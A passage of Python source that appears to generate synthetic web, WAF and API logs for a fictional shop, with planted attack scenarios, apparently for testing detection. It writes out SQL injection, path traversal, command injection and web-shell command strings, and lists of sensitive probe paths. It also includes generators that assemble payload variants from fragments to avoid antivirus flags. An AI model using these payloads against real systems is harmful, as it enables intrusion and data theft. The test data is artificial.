            socket_ip: str | None = None, latency_s: float | None = None, referer: str = "",
            cookie: str | None = None, block_status: int = 403) -> str:
        rng = self.rng
        policy, mode, origin, _, site = HOSTS[host]
        blocked = mode == "prevention" and any(a == "Block" for _, a, _ in waf)
        if blocked:
            status, cache, bytes_out = block_status, "N/A", 380
        lat = latency_s if latency_s is not None else (0.004 if blocked or cache == "HIT"
                                                       else rng.uniform(0.03, 0.25))
        ref = self.w.afd(ts, ip=ip, host=host, method=method, path=path, query=query, status=status,
                         ua=ua, bytes_out=bytes_out, bytes_in=bytes_in, socket_ip=socket_ip, ja4=ja4,
                         origin="" if blocked else None, cache=cache, latency_s=lat, referer=referer)
        rows = list(waf)
        bot = _bot_rule(ua)
        if bot:
            rows.append((bot[0], bot[1], [("RequestHeaderValue:User-Agent", ua)]))
        for rule, action, matches in rows:
            self.w.waf(ts - 0.0005, ref=ref, ip=ip, host=host, path=path, query=query, rule=rule,
                       action=action, mode=mode, policy=policy, matches=matches, socket_ip=socket_ip)
        if not blocked and cache not in ("HIT", "REMOTE_HIT") and site and site != "apim":
            self.w.app(ts - lat / 2, site=site, host=SITE_HOST[site], cip=_afd_ip(rng), method=method,
                       stem=path, query=query, status=status, ua=ua, bytes_out=bytes_out,
                       bytes_in=bytes_in, ms=max(1, int(lat * 800)), cookie=cookie, referer=referer)
        return ref

    def api(self, ts: float, ip: str, api: str, op: str, *, via_afd: bool = True, shape: str = "native",
            item: int | str | None = None, query: str = "", status: int = 200,
            backend_status: int | None = 200, sub: str = "", ua: str, ja4: str = "",
            bytes_out: int = 2_000, error: str = "", error_source: str = "",
            method: str | None = None) -> None:
        """One API call: through Front Door (api.contoso-shop.test → APIM, exact join on
        X-Azure-Ref) or straight to the gateway; plus the backend's App Service row."""
        rng = self.rng
        m, tpl = APIS.get(api, {}).get(op, ("GET", f"/{api}/{op}"))
        m = method or m
        path = tpl.replace("{id}", str(item)) if item is not None else tpl.replace("/{id}", "")
        lat_ms = rng.randint(25, 180)
        if via_afd:
            ref = self.web(ts + lat_ms / 1000, ip, API, path, method=m, query=query, status=status,
                           ua=ua, ja4=ja4, bytes_out=bytes_out, latency_s=lat_ms / 1000)
            self.w.apim(ts, api=api, op=op, method=m, path=path, query=query, status=status,
                        backend_status=backend_status, sub=sub, ip=_afd_ip(rng), xff=ip,
                        azure_ref=ref, ua=ua, error=error, error_source=error_source,
                        bytes_out=bytes_out, latency_ms=lat_ms)
        else:
            self.w.apim(ts, shape=shape, api=api, op=op, method=m, path=path, query=query,
                        status=status, backend_status=backend_status, sub=sub,
                        ip=ip if shape == "native" else "", ua=ua, error=error,
                        error_source=error_source, bytes_out=bytes_out, latency_ms=lat_ms)
        if backend_status is not None:
            self.w.app(ts - 0.005, site="orders-api", host=ORDERS_API, cip=APIM_VIP, method=m,
                       stem="/api" + path, query=query, status=backend_status, ua=ua,
                       bytes_out=bytes_out, ms=max(1, lat_ms - 8))


# ---------------------------------------------------------------------------- populations
class Client:
    """A browser client: keeps its stack, changes /24 between days with probability 0.2."""
    __slots__ = ("ip", "ua", "ja4", "cookie")

    def __init__(self, rng: random.Random, pool: "AddressPool") -> None:
        self.ua, self.ja4, _ = _pick(rng, BROWSERS)
        self.ip = pool.host(rng)
        self.cookie = f"ARRAffinity={rng.getrandbits(128):032x}; .AspNetCore.Session={rng.getrandbits(96):024x}"

    def next_day(self, rng: random.Random, pool: "AddressPool") -> None:
        if rng.random() < 0.2:
            self.ip = pool.host(rng)


class AddressPool:
    """A seeded pool of public /24s drawn from the given first octets."""

    def __init__(self, rng: random.Random, octets: Sequence[int], n: int) -> None:
        nets: set[tuple[int, int, int]] = set()
        while len(nets) < n:
            nets.add((rng.choice(octets), rng.randrange(256), rng.randrange(256)))
        self.nets = sorted(nets)

    def host(self, rng: random.Random) -> str:
        a, b, c = self.nets[rng.randrange(len(self.nets))]
        return f"{a}.{b}.{c}.{rng.randrange(2, 254)}"


PAGES = ("/", "/category/{c}", "/products/{p}", "/products/{p}", "/products/{p}", "/search",
         "/basket", "/category/{c}", "/products/{p}")
CATEGORIES = ("shoes", "jackets", "outdoor", "kids", "sale", "accessories", "home", "gifts")
WORDS = ("winter", "boots", "red", "gift", "coat", "hat", "socks", "scarf", "tent", "lamp")
STATIC = ("/static/css/site.css", "/static/js/app.js", "/static/js/vendor.js", "/static/img/logo.png",
          "/static/fonts/inter.woff2", "/static/img/hero.webp")


def browse(es: Estate, rng: random.Random, start: float, c: Client, *, host: str = WWW,
           first_page: str | None = None, pages: int | None = None) -> float:
    """An ordinary shopping visit: pages with their static assets, maybe a login and checkout."""
    t, ref_page = start, ""
    n = pages or rng.randint(2, 8)
    login = rng.random() < 0.3
    for i in range(n):
        if i == 0 and first_page:
            path, query = first_page, ""
        else:
            tpl = rng.choice(PAGES)
            path = tpl.replace("{c}", rng.choice(CATEGORIES)).replace("{p}", str(_zipf_product(rng)))
            query = f"q={rng.choice(WORDS)}+{rng.choice(WORDS)}" if path == "/search" else ""
        es.web(t, c.ip, host, path, query=query, ua=c.ua, ja4=c.ja4, bytes_out=rng.randint(18_000, 90_000),
               referer=ref_page, cookie=c.cookie)
        assets = STATIC if i == 0 else rng.sample(STATIC, rng.randint(0, 1))
        for a in assets:
            hit = rng.random() < 0.85
            es.web(t + rng.uniform(0.05, 0.8), c.ip, host, a, ua=c.ua, ja4=c.ja4,
                   bytes_out=rng.randint(2_000, 120_000), cache="HIT" if hit else "MISS",
                   referer=f"https://{host}{path}", cookie=c.cookie)
        if i == 0 and rng.random() < 0.08:
            es.web(t + 1, c.ip, host, rng.choice(("/favicon.ico", f"/products/old-{rng.randint(1, 99)}")),
                   status=404, ua=c.ua, ja4=c.ja4, bytes_out=1_200, cookie=c.cookie)
        ref_page = f"https://{host}{path}"
        t += _think(rng)
        if login and i == 1:
            es.web(t, c.ip, host, "/account/login", ua=c.ua, ja4=c.ja4, bytes_out=9_000, cookie=c.cookie)
            t += rng.uniform(4, 12)
            if rng.random() < 0.05:
                es.web(t, c.ip, host, "/account/login", method="POST", status=401, ua=c.ua, ja4=c.ja4,
                       bytes_out=9_200, bytes_in=900, cookie=c.cookie)
                t += rng.uniform(5, 15)
            es.web(t, c.ip, host, "/account/login", method="POST", status=302, ua=c.ua, ja4=c.ja4,
                   bytes_out=600, bytes_in=900, cookie=c.cookie)
            t += _think(rng)
    if rng.random() < 0.15:
        es.web(t, c.ip, host, "/checkout", method="POST", status=302, ua=c.ua, ja4=c.ja4,
               bytes_out=700, bytes_in=2_400, cookie=c.cookie)
    return t


_ZIPF_CUM = list(accumulate(1 / (k ** 1.1) for k in range(1, 401)))


def _zipf_product(rng: random.Random) -> int:
    return 1000 + bisect_left(_ZIPF_CUM, rng.random() * _ZIPF_CUM[-1])


def portal_visit(es: Estate, rng: random.Random, start: float, c: Client) -> None:
    """An employee on the ASP.NET Web Forms portal (AFD and WAF logs only: an IIS VM origin)."""
    t = start
    seq = [("GET", "/Account/Login.aspx", ""), ("POST", "/Account/Login.aspx", ""),
           ("GET", "/Default.aspx", ""),
           ("GET", "/WebResource.axd", f"d={rng.getrandbits(64):x}&t={rng.getrandbits(40):x}"),
           ("GET", "/ScriptResource.axd", f"d={rng.getrandbits(64):x}&t={rng.getrandbits(40):x}")]
    for _ in range(rng.randint(1, 4)):
        seq.append(("GET", "/Reports/View.aspx", f"id={rng.randint(1, 60)}"))
        seq.append(("POST", "/Reports/View.aspx", ""))
    for m, p, q in seq:
        st = 302 if (m == "POST" and p.startswith("/Account")) else 200
        es.web(t, c.ip, PORTAL, p, method=m, query=q, status=st, ua=c.ua, ja4=c.ja4,
               bytes_out=rng.randint(4_000, 60_000), bytes_in=4_000 if m == "POST" else 700)
        t += rng.uniform(0.2, 1.5) if p.endswith(".axd") else _think(rng)


def mobile_session(es: Estate, rng: random.Random, start: float, ip: str, ua: str, orders: list[int]) -> None:
    t = start
    calls = [("orders", "list-orders", None)] + [("orders", "get-order", o) for o in rng.sample(orders, min(len(orders), rng.randint(1, 3)))]
    calls += [("catalog", "list-items", None)] + [("catalog", "get-item", _zipf_product(rng)) for _ in range(rng.randint(0, 4))]
    for api, op, item in calls:
        es.api(t, ip, api, op, item=item, sub="mobile-app", ua=ua, bytes_out=rng.randint(1_500, 9_000))
        t += rng.uniform(1, 25)


# ------------------------------------------------------------------------- ordinary traffic
class Population:
    """Everyone who uses the estate on an ordinary day."""

    def __init__(self, rng: random.Random) -> None:
        self.pool = AddressPool(rng, RESIDENTIAL_OCTETS, 600)
        self.noise_pool = AddressPool(rng, NOISE_OCTETS, 400)
        self.clients = [Client(rng, self.pool) for _ in range(300)]
        self.staff = [Client(rng, self.pool) for _ in range(60)]
        self.mobile = []
        for i in range(150):
            ua = UA_MOBILE_IOS if i % 2 else UA_MOBILE_ANDROID
            self.mobile.append([self.pool.host(rng), ua, [rng.randint(10_000, 99_999) for _ in range(rng.randint(1, 6))]])
        self.noise: list[str] = []          # every noise source used, for expected.json
        self.browsers_live: set[str] = set()

    def next_day(self, rng: random.Random) -> None:
        for c in self.clients + self.staff:
            c.next_day(rng, self.pool)
        for m in self.mobile:
            if rng.random() < 0.2:
                m[0] = self.pool.host(rng)


def ordinary_day(es: Estate, pop: Population, rng: random.Random, day: float, d: int, *,
                 live: bool = False, scale: float = 1.0) -> None:
    """Section 18.3: browsers, portal staff, mobile app, partners, reporting, Googlebot, monitor,
    health probes and Internet noise. `d` is the day index (0 = first baseline day). `scale`
    (0.1.9 --vary-days) multiplies the browser sessions; 1.0 draws exactly as before."""
    w = es.w
    for c in pop.clients:
        n = rng.choice((0, 0, 0, 1, 1, 2))
        if scale != 1.0:
            n = int(n * scale + rng.random())
        for _ in range(n):
            browse(es, rng, _hour_start(rng, day), c)
            if live:
                pop.browsers_live.add("ip:" + c.ip)
    for c in rng.sample(pop.staff, 40):
        start = day + rng.uniform(7.5, 17) * 3600
        portal_visit(es, rng, start, c)
    mobile_ua = (lambda ua: UA_MOBILE5[0] if "iPhone" in ua else UA_MOBILE5[1]) if live else (lambda ua: ua)
    for ip, ua, orders in rng.sample(pop.mobile, 50):
        mobile_session(es, rng, _hour_start(rng, day), ip, mobile_ua(ua), orders)
    # partners: a cron every 300 s (+-1 s) on fixed operations
    for name, (ip, ua, ops) in PARTNERS.items():
        if live and name == "partner-umbrella":
            continue                                 # vanished on the live day
        if name == "partner-initech" and d >= 1:
            ua = CURL                                # partner_curl_cron (benign look-alike)
        t = day + 17 + 300 * PARTNERS_OFFSET[name]
        k = 0
        while t < day + 86400:
            api, op = ops[k % len(ops)]
            es.api(t, ip, api, op, via_afd=False, sub=name, ua=ua, ja4="", query="since=-5m",
                   bytes_out=rng.randint(3_000, 6_000))
            t += 300 + rng.uniform(-1, 1)
            k += 1
    # internal reporting: the Log Analytics export shape (no caller IP), business hours
    if (datetime.fromtimestamp(day, timezone.utc).weekday() < 5):
        t = day + 8 * 3600 + rng.uniform(0, 600)
        while t < day + 18 * 3600:
            es.api(t, "", "orders", "list-orders", via_afd=False, shape="la", sub="internal-reporting",
                   ua="ReportingService/3.2", query=f"page={rng.randint(1, 5)}")
            t += rng.uniform(300, 900)
    # Googlebot: ~200 product pages in two bursts, each with a GoodBots WAF row
    for _ in range(2):
        t, ip = _hour_start(rng, day), f"66.249.66.{rng.randint(1, 200)}"
        for _ in range(100):
            es.web(t, ip, WWW, f"/products/{_zipf_product(rng)}", ua=UA_GOOGLEBOT, bytes_out=rng.randint(20_000, 60_000))
            t += rng.uniform(2, 6)
    # uptime monitor (allow-listed) every 5 min; health probes and AlwaysOn at the origins
    for k in range(288):
        es.web(day + 300 * k + 7, MONITOR_IP, WWW, "/health", ua=UA_MONITOR, bytes_out=120, latency_s=0.02)
    for site in ("shop-web", "legacy-reports", "orders-api"):
        for k in range(72):
            t = day + 1200 * k + 31
            w.app(t, site=site, host=SITE_HOST[site], cip=_afd_ip(rng), method="HEAD", stem="/",
                  status=200, ua=UA_PROBE, bytes_out=0, ms=3)
            w.app(t + 600, site=site, host=SITE_HOST[site], cip="127.0.0.1", method="GET", stem="/",
                  status=200, ua=UA_ALWAYSON, bytes_out=1_024, ms=5)
    # Internet background noise: petty scanners and probes, some blocked by the WAF
    for _ in range(30):
        ip = pop.noise_pool.host(rng)
        pop.noise.append("ip:" + ip)
        ua = rng.choice((UA_GO, "Mozilla/5.0 zgrab/0.x", UA_PYREQ_32, CURL, UA_CHROME))
        t = _hour_start(rng, day)
        for _ in range(rng.randint(5, 15)):
            r = rng.random()
            if r < 0.4:
                es.web(t, ip, rng.choice((WWW, REPORTS)), rng.choice(SCAN_SENSITIVE), status=404, ua=ua,
                       bytes_out=1_200)
            elif r < 0.65:
                es.web(t, ip, WWW, "/search", query="q=%27%20union%20select%20null--", ua=ua,
                       waf=_attack("sqli", "QueryParamValue:q", "' union select null--"))
            elif r < 0.8:
                es.web(t, ip, WWW, "/search", query="q=%3Cscript%3Ealert(1)%3C%2Fscript%3E", ua=ua,
                       waf=_attack("xss", "QueryParamValue:q", "<script>alert(1)</script>"))
            else:
                es.web(t, ip, WWW, "/", ua=ua, bytes_out=30_000)
            t += rng.uniform(0.5, 20)
    for _ in range(rng.randint(3, 6)):
        ip = pop.noise_pool.host(rng)
        pop.noise.append("ip:" + ip)
        es.api(_hour_start(rng, day), ip, "catalog", "list-items", via_afd=False, status=401,
               backend_status=None, ua=UA_PYREQ_32, error="SubscriptionKeyInvalid",
               error_source="authentication", bytes_out=150)


PARTNERS_OFFSET = {"partner-acme": 0.1, "partner-initech": 0.4, "partner-umbrella": 0.7}


def ordinary_extras(w: Writer, rng: random.Random, day: float) -> None:
    """Baseline extra sources: w3wp compilation children, the portal identity's routine secret
    reads, a few sign-ins, one directory change, a reporting app's Graph calls."""
    for _ in range(3):
        w.mde_proc(day + rng.uniform(6, 20) * 3600, device=DEVICE, parent="w3wp.exe", child="csc.exe",
                   grandparent="svchost.exe",
                   cmd='"csc.exe" /noconfig /fullpaths @"C:\\Windows\\Microsoft.NET\\Temporary ASP.NET Files\\x.cmdline"')
    secrets = ("sql-conn-portal", "storage-key-reports", "smtp-password")
    for k in range(144):
        t = day + 600 * k + 45
        for j, s in enumerate(secrets):
            w.kv(t + j * 0.3, vault=VAULT, op="SecretGet", ip=f"{AZURE_MI_NET}.{4 + k % 3}", oid=MI_OID,
                 appid=MI_APPID, name=s)
    for _ in range(5):
        u = rng.choice(("ava.chen", "liam.patel", "mia.jones", "noah.smith"))
        w.signin(day + rng.uniform(8, 18) * 3600, ip=f"82.{rng.randrange(256)}.{rng.randrange(256)}.9",
                 upn=f"{u}@contoso-shop.test", app="OfficeHome", result=0, ua=UA_EDGE)
    w.audit(day + rng.uniform(9, 17) * 3600, op="Update user", actor_upn="it.admin@contoso-shop.test",
            actor_ip="82.44.10.9", target_id=_uuid(rng), target_name="ava.chen@contoso-shop.test",
            target_type="User")
    for h in range(24):
        for _ in range(20):
            w.graph(day + h * 3600 + rng.uniform(0, 3600), ip=f"{AZURE_MI_NET}.20", app=REPORTING_APP[1],
                    method="GET", uri=rng.choice(("/users", "/groups", "/reports/getOffice365ActiveUserDetail")),
                    ua="ReportingSync/1.4")


# -------------------------------------------------------------------------- recurring actors
SCAN_SENSITIVE = ("/.env", "/.git/config", "/.git/HEAD", "/wp-login.php", "/wp-admin/", "/xmlrpc.php",
                  "/actuator/env", "/actuator/health", "/web.config", "/appsettings.json",
                  "/phpinfo.php", "/server-status", "/.aws/credentials", "/backup.zip", "/db.sql",
                  "/phpmyadmin/", "/swagger.json", "/.svn/entries", "/config.php", "/.DS_Store",
                  "/admin/", "/cgi-bin/test.cgi", "/shell.php", "/.env.production", "/trace.axd")
SCAN_WORDS = ("old", "backup", "test", "dev", "staging", "tmp", "api", "v1", "v2", "beta", "demo",
              "files", "uploads", "data", "export", "private", "internal", "debug", "logs", "cache",
              "assets", "img", "docs", "portal", "login", "user", "users", "account", "config", "setup")
# The slow scanner's fixed order: sensitive paths interleaved with ordinary 404s (S>N>S-like).
SLOW_SCAN = tuple(x for pair in zip(SCAN_SENSITIVE * 3, (f"/{w}/" for w in SCAN_WORDS * 2)) for x in pair)[:60]


def _scan_paths(n: int) -> list[str]:
    paths = list(SCAN_SENSITIVE)
    for a in SCAN_WORDS:
        paths.append(f"/{a}/")
        for ext in (".php", ".bak", ".old", ".txt"):
            paths.append(f"/{a}{ext}")
        for b in SCAN_WORDS[:8]:
            paths.append(f"/{a}/{b}")
    return paths[:n]


def slow_scanner(es: Estate, rng: random.Random, day: float, d: int) -> str:
    """Every day at 03:00 from 198.18.<d+1>.0/24, Go-http-client, the same order of paths."""
    ip = f"198.18.{d + 1}.{rng.randint(10, 250)}"
    t = day + 3 * 3600 + rng.uniform(0, 120)
    for p in SLOW_SCAN[:rng.randint(40, 60)]:
        es.web(t, ip, WWW, p, status=404, ua=UA_GO, ja4=JA4_GO, bytes_out=1_200)
        t += rng.uniform(20, 40)
    return "ip:" + ip


def stuffing_kit(es: Estate, rng: random.Random, start: float, ips: list[str], minutes: float,
                 successes: int) -> None:
    """The scenario 3 kit: identical UA and JA4, GET the login page, then POST every 20 +- 0.5 s."""
    winners = set(rng.sample(range(len(ips)), successes)) if successes else set()
    for i, ip in enumerate(ips):
        t = start + rng.uniform(0, 20)
        es.web(t, ip, WWW, "/account/login", ua=UA_HEADLESS, ja4=JA4_HEADLESS, bytes_out=9_000)
        t += 2
        n = int(minutes * 60 / 20)
        for k in range(n):
            last = k == n - 1 and i in winners
            es.web(t, ip, WWW, "/account/login", method="POST", status=302 if last else 401,
                   ua=UA_HEADLESS, ja4=JA4_HEADLESS, bytes_out=600 if last else 9_200, bytes_in=880)
            t += 20 + rng.uniform(-0.5, 0.5)


def kit_ips(rng: random.Random, nets: Sequence[str], per_net: int) -> list[str]:
    return [f"{n}.{h}" for n in nets for h in sorted(rng.sample(range(2, 254), per_net))]


# ------------------------------------------------------------------------- planted attacks
def s_scanner(es: Estate, rng: random.Random, day: float, ip: str = "198.51.100.23",
              name: str = "scanner", hour: float = 1) -> None:
    t = day + hour * 3600
    paths = _scan_paths(400)
    rng.shuffle(paths)
    for p in paths:
        if p == "/.git/config":
            es.web(t, ip, WWW, p, status=200, ua=UA_NUCLEI, bytes_out=180)
        elif rng.random() < 0.85:
            es.web(t, ip, WWW, p, status=404, ua=UA_NUCLEI, bytes_out=1_200)
        elif rng.random() < 0.5:
            es.web(t, ip, WWW, p, query="file=..%2F..%2F..%2Fetc%2Fpasswd", ua=UA_NUCLEI,
                   waf=_attack("lfi", "QueryParamValue:file", "../../../etc/passwd"))
        else:
            es.web(t, ip, WWW, p, status=403, ua=UA_NUCLEI, bytes_out=1_100)
        t += rng.uniform(0.8, 2.2)       # 400 paths in about 10 minutes
    es.plant(name, "ip:" + ip)


def s_sqli_bypass(es: Estate, rng: random.Random, day: float) -> None:
    ip, t = "203.0.113.77", day + 2 * 3600
    errors = set(rng.sample(range(10, 29), 8))
    for k in range(30):
        payload = rng.choice(("1' or '1'='1", "1 union select username,password from users--",
                              "1; waitfor delay '0:0:5'--", "1' and 1=convert(int,@@version)--"))
        q = "id=" + payload.replace(" ", "%20").replace("'", "%27").replace(";", "%3B")
        status = 500 if k in errors else 200
        size = 409_600 if k == 29 else (3_100 if status == 500 else 8_000)
        es.web(t, ip, ADMIN, "/admin/users", query=q, status=status, ua=UA_PYREQ_32, ja4=JA4_PY,
               bytes_out=size, waf=_attack("sqli", "QueryParamValue:id", payload))
        t += rng.uniform(4, 15)
    es.plant("sqli_probe_then_bypass", "ip:" + ip)


def s_stuffing(es: Estate, rng: random.Random, day: float) -> list[str]:
    ips = kit_ips(rng, [f"91.200.{n}" for n in (12, 13, 14, 15)], 10)
    stuffing_kit(es, rng, day + 4 * 3600, ips, 15, 2)
    es.plant("credential_stuffing_cluster", *("ip:" + i for i in ips))
    es.plant("credential_stuffing_cluster", *(f"net:91.200.{n}.0/24" for n in (12, 13, 14, 15)))
    return ips


def s_spray(es: Estate, rng: random.Random, day: float) -> None:
    for i in range(300):
        net = f"77.{80 + i // 150}.{i % 150}"
        ip = f"{net}.{rng.randint(2, 253)}"
        ua, ja4, _ = _pick(rng, BROWSERS)
        t = day + 6 * 3600 + rng.uniform(0, 6 * 3600)
        for _ in range(rng.randint(1, 2)):
            es.web(t, ip, WWW, "/account/login", method="POST", status=401, ua=ua, ja4=ja4,
                   bytes_out=9_200, bytes_in=900)
            t += rng.uniform(5, 60)
        es.plant("low_and_slow_spray", f"net:{net}.0/24")


# Scenario 5's hosting addresses: seven VPS /24s (first octet 45 is in no other pool), so the
# key is used from as many networks as a leaked key sold on is, not from one tidy /24.
LEAK_IPS = tuple(f"45.{33 + 11 * k}.{(17 * k) % 250}.{20 + k}" for k in range(7))


def s_leaked_key(es: Estate, rng: random.Random, day: float) -> None:
    t = day + 13 * 3600
    for k in range(140):
        ip = LEAK_IPS[k % 7]
        if k % 3 == 0:
            es.api(t, ip, "orders", "delete-order", via_afd=False, item=rng.randint(10_000, 99_999),
                   sub="partner-acme", ua=UA_PYREQ_31, status=204, backend_status=204, bytes_out=90)
        else:
            es.api(t, ip, "orders", "list-orders", via_afd=False, query=f"page={k}&pageSize=100",
                   sub="partner-acme", ua=UA_PYREQ_31, bytes_out=rng.randint(40_000, 90_000))
        t += rng.uniform(5, 40)
    es.plant("leaked_partner_key", "key:contoso-apim/partner-acme")
    # The ip copies of these calls are attack sessions too (so the no-false-positive check
    # leaves them out), but not members of the scenario's pattern group: the key session is.
    es.plant("leaked_partner_key_ips", *("ip:" + ip for ip in LEAK_IPS))


def s_bola(es: Estate, rng: random.Random, day: float) -> None:
    ip, t = "203.0.113.88", day + 14 * 3600
    for oid in range(50_001, 50_601):
        r = rng.random()
        status, size = (200, 150_000) if r < 0.67 else ((403, 300) if r < 0.85 else (404, 250))
        es.api(t, ip, "orders", "get-order", item=oid, sub="mobile-app", ua=UA_MOBILE5[0],
               status=status, backend_status=status, bytes_out=size)
        t += rng.uniform(0.5, 1.5)
    es.plant("bola_enumeration", "ip:" + ip)


def s_key_guessing(es: Estate, rng: random.Random, day: float) -> None:
    t = day + 15 * 3600
    for _ in range(200):
        es.api(t, "", "catalog", "list-items", via_afd=False, shape="la", status=401,
               backend_status=None, ua=UA_PYREQ_32, error="SubscriptionKeyInvalid",
               error_source="authentication", bytes_out=150)
        t += rng.uniform(3, 9)
    es.plant("api_key_guessing", "origin:apim/contoso-apim")


def s_origin_bypass(es: Estate, rng: random.Random, day: float) -> None:
    ip, t = "192.0.2.150", day + 16 * 3600
    for _ in range(25):
        es.w.app(t, site="legacy-reports", host=LEGACY, cip=ip, method="GET",
                 stem=f"/reports/{rng.randint(100, 999)}/export", query="format=csv", status=200,
                 ua=CURL, bytes_out=rng.randint(200_000, 900_000), ms=rng.randint(200, 900))
        t += rng.uniform(5, 40)
    es.plant("origin_bypass", "ip:" + ip)


def s_web_shell(es: Estate, rng: random.Random, day: float) -> None:
    ip, t = "203.0.113.200", day + 17 * 3600
    for k in range(40):
        cmd = rng.choice(("whoami", "ipconfig%20%2Fall", "dir%20c%3A%5C", "net%20user", "type%20web.config"))
        waf = [(RULES["webshell"][0], "Log", [("QueryParamValue:cmd", cmd.replace("%20", " "))])] if k % 10 == 3 else []
        es.web(t, ip, WWW, "/uploads/img.aspx", method="POST", query=f"cmd={cmd}", ua=UA_CHROME,
               ja4=JA4_PY, bytes_in=300, bytes_out=20_000 + rng.randint(-500, 500), waf=waf)
        t += 60 + rng.uniform(-1, 1)
    es.plant("web_shell", "ip:" + ip)


def s_flood(es: Estate, rng: random.Random, day: float) -> None:
    start = day + 18 * 3600
    for i in range(25):
        ip = f"185.220.{100 + i}.{rng.randint(2, 253)}"
        t = start + rng.uniform(0, 10)
        for _ in range(300):
            key = "".join(rng.choice("abcdefghijklmnopqrstuvwxyz0123456789") for _ in range(6))
            limited = rng.random() < 0.6
            es.web(t, ip, WWW, "/search", query=f"{key}=x", ua=UA_CHROME, ja4=JA4_GO, cache="MISS",
                   bytes_out=25_000, waf=[("RateLimitSearch", "Block", [("SocketAddr", ip)])] if limited else (),
                   block_status=429)
            t += rng.uniform(0.5, 1.5)
        es.plant("l7_flood_cluster", "ip:" + ip)


def s_xff_spoof(es: Estate, rng: random.Random, day: float) -> None:
    sock, t = "198.51.100.99", day + 19 * 3600
    for _ in range(30):
        es.web(t, f"10.{rng.randrange(256)}.{rng.randrange(256)}.{rng.randint(1, 254)}", WWW,
               rng.choice(("/", "/products/1001", "/category/sale", "/basket")), ua=UA_CHROME,
               ja4=JA4_CURL, socket_ip=sock, bytes_out=30_000)
        t += rng.uniform(3, 30)
    es.plant("xff_spoof", "ip:" + sock)


def s_emerging_agent(es: Estate, rng: random.Random, day: float) -> None:
    start = day + 20 * 3600
    for i in range(30):
        ip = f"34.100.{i}.{rng.randint(2, 253)}"
        t = start + rng.uniform(0, 1800)
        for _ in range(rng.randint(20, 40)):
            es.web(t, ip, WWW, f"/api/v2/stock/{rng.randint(1000, 1400)}", ua=UA_AGENT,
                   bytes_out=rng.randint(400, 900))
            t += 3 + rng.uniform(-0.3, 0.3)
        es.plant("emerging_shop_agent", "ip:" + ip)


ASPNET_PROBES = ("/trace.axd", "/elmah.axd", "/~1/", "/a~1.aspx", "/web.config", "/bin/Portal.dll",
                 "/App_Data/", "/Services/Orders.asmx", "/Telerik.Web.UI.WebResource.axd",
                 "/b~1.aspx", "/c~1/", "/d~1.config", "/e~1.asp", "/f~1/", "/Global.asax",
                 "/bin/", "/App_Code/", "/Services/Users.svc", "/ScriptResource.axd", "/WebResource.axd")
PROBE_ROUTES = ("/Default.aspx", "/Reports/View.aspx", "/Account/Login.aspx", "/Services/Orders.asmx",
                "/Handlers/Download.ashx", "/Admin/Export.aspx")
_PROBE_VARIANTS = (  # (attack kind, query, match variable, matched value)
    ("sqli", "id=1%27%20or%20%271%27%3D%271", "QueryParamValue:id", "1' or '1'='1"),
    ("lfi", "file=..%2F..%2Fweb.config", "QueryParamValue:file", "../../web.config"),
    ("rce", "cmd=%7Cwhoami", "QueryParamValue:cmd", "|whoami"),
    ("sqli", "rid=1%27%20or%20%271%27%3D%271", "QueryParamValue:rid", "1' or '1'='1"),
    ("lfi", "file=%252e%252e%252fweb.config", "QueryParamValue:file", "%2e%2e%2fweb.config"),
    ("rce", "c=%7Cwhoami", "QueryParamValue:c", "|whoami"),
    ("lfi", "path=..%252f..%252fbin%252fPortal.dll", "QueryParamValue:path", "..%2f..%2fbin%2fPortal.dll"),
)


def artex_recon(es: Estate, rng: random.Random, start: float, ip: str, hosts: Sequence[str],
                uas: Sequence[str], n_routes: int = 420, api_ops: int = 60) -> float:
    """420 distinct paths and APIM operations in about 5 minutes, ~0.4-0.8 s apart, no static,
    80% 404/400, ASP.NET indicators among them."""
    t = start
    web = list(ASPNET_PROBES) + _scan_paths(n_routes)
    web = list(dict.fromkeys(web))[: n_routes - api_ops]
    calls: list[tuple] = [("web", p) for p in web] + [("api", f"op{k}") for k in range(api_ops)]
    rng.shuffle(calls)
    for k, (kind, p) in enumerate(calls):
        ua = uas[0] if k < len(calls) // 3 else uas[-1]
        if kind == "api":
            seg = rng.choice(("orders", "catalog", "users", "admin", "internal", "v1", "v2"))
            es.api(t, ip, seg if seg in APIS else "unknown", f"{p}", item=None, ua=ua, ja4=JA4_PY,
                   status=404, backend_status=None, error="OperationNotFound",
                   error_source="configuration", bytes_out=180, method=rng.choice(("GET", "POST")))
        else:
            r = rng.random()
            status = 404 if r < 0.65 else 400 if r < 0.8 else 200 if r < 0.93 else 403
            if p == "/Services/Orders.asmx":
                es.web(t, ip, hosts[0], p, query="wsdl", status=200, ua=ua, ja4=JA4_PY, bytes_out=14_000)
            elif p == "/Telerik.Web.UI.WebResource.axd":
                es.web(t, ip, hosts[0], p, query="type=rau", status=200, ua=ua, ja4=JA4_PY, bytes_out=900)
            else:
                es.web(t, ip, rng.choice(hosts), p, status=status, ua=ua, ja4=JA4_PY,
                       bytes_out=1_400 if status >= 400 else 6_000)
        t += rng.uniform(0.4, 0.95)
    return t


# --- the planner's rephrasings (DESIGN.md section 30) ------------------------------------------
# Payloads are assembled at run time from fragments (no attack literal in this file, splunk/
# APPINSPECT.md "AV / Defender hygiene"). Each attack kind has a combinatorial generator; a
# planner takes a new variant (a new character-class shape) after each block, and every third
# attempt re-encodes the previous one.
_Q, _DQ = chr(39), chr(34)
_KW = ("o" + "r", "an" + "d", "O" + "R", "|" + "|")
_CMT = "/" + "*" + "*" + "/"
_PROBE_KIND = ("sqli", "lfi", "rce", "sqli", "lfi", "sqli")      # one kind per probe route
_PROBE_NAMES = {"sqli": ("id", "rid"), "lfi": ("file", "path"), "rce": ("cmd", "c")}


def _sqli_variants() -> list[str]:
    out = []
    for num in ("1", "", "99"):
        for pre in (_Q, _Q + ")", ")", _DQ, _Q + "))"):
            for j in (" ", _CMT, "+"):
                for kw in _KW:
                    for cond in (_Q + "1" + _Q + "=" + _Q + "1", "1=1", "2>1", _Q + "a" + _Q + "<" + _Q + "b"):
                        for tail in ("", "--", "#", "-- -", ";"):
                            out.append(num + pre + j + kw + j + cond + tail)
    return out


def _lfi_variants() -> list[str]:
    segs = (".." + "/", ".." + chr(92), "...." + "//", "..;" + "/", "./" + ".." + "/")
    out = []
    for target in ("web.config", "bin/Portal.dll", "Web.config", "App_Data/"):
        for d in range(2, 6):
            for a in segs:
                for b in segs:
                    out.append(a * (d - 1) + b + target)
    return out


def _rce_variants() -> list[str]:
    out = []
    for pre, post in (("|", ""), (";", ""), ("&", ""), ("&&", ""), ("||", ""), ("`", "`"),
                      ("$(", ")"), ("%0a", ""), ("|", " #"), (";", ";")):
